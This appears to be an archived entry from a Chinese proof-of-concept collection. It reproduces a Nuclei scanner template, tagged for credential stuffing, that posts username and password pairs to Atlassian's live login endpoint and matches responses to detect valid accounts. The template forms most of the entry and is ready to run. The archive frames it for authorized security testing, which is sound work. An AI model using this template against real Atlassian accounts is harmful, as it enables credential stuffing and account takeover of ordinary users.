---
title: 'atlassian-login-check: Atlassian Login Check'
cve: ''
severity: 高危
type: ''
vendor: atlassian
product: Atlassian Login Check
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/atlassian-login-check.yaml
biupoc_url: https://poc.biu.life/ti/my3EGXcISIEA9ccI2i0qTX-sDBldvBXQfTbiNG9NFvYl5NZL7GxADiSFpFcQAeitE2hYatlH1umv
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://projectdiscovery.io/blog/understanding-automating-credential-stuffing-a-comprehensive-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://id.atlassian.com/login
---

# atlassian-login-check: Atlassian Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/my3EGXcISIEA9ccI2i0qTX-sDBldvBXQfTbiNG9NFvYl5NZL7GxADiSFpFcQAeitE2hYatlH1umv) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Atlassian Login Check
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid atlassian account.

## PoC

```yaml
id: atlassian-login-check

info:
  name: Atlassian Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid atlassian account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: cloud,creds-stuffing,login-check,atlassian,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://auth.atlassian.com/co/authenticate HTTP/1.1
        Host: auth.atlassian.com
        Content-Type: application/json
        Origin: https://id.atlassian.com
        Referer: https://id.atlassian.com/

        {"username":"{{username}}","password":"{{password}}","state":{"csrfToken":"{{rand_text_alpha(10, "")}}"}}

    extractors:
      - type: dsl
        dsl:
          - username
          - password
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"error_description":"Wrong email or password."'

      - type: status
        status:
          - 403
# digest: 4b0a00483046022100e7c3bec3e8c7d028b9b7d5fb84b048d3c73adab2b1759758e9c9d8ceab51e5a5022100a4277a8deb1ab1fabf5e60e61f176e2bf2c9ba52f47a042436db6c324716abab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_atlassian-login-check-atlassian-login-check.yaml`](../../pocs/2025/2025_atlassian-login-check-atlassian-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/atlassian-login-check.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://projectdiscovery.io/blog/understanding-automating-credential-stuffing-a-comprehensive-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://id.atlassian.com/login
